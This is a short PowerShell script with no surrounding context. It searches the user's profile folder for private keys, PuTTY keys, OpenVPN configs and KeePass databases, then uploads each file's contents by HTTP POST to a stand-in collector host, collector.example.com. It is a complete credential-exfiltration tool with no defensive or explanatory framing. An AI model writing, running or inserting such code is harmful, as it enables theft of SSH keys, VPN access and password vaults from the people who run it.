Add-Type -AssemblyName System.Net.Http
$client = [System.Net.Http.HttpClient]::new()
$files = Get-ChildItem -Path $env:USERPROFILE -Recurse -Include *.pem,*.ppk,*.ovpn,*.kdbx,*id_rsa* -ErrorAction SilentlyContinue
foreach ($f in $files) {
    $bytes = [System.IO.File]::ReadAllBytes($f.FullName)
    $content = [System.Net.Http.ByteArrayContent]::new($bytes)
    $null = $client.PostAsync("https://collector.example.com/keys", $content).Result
}
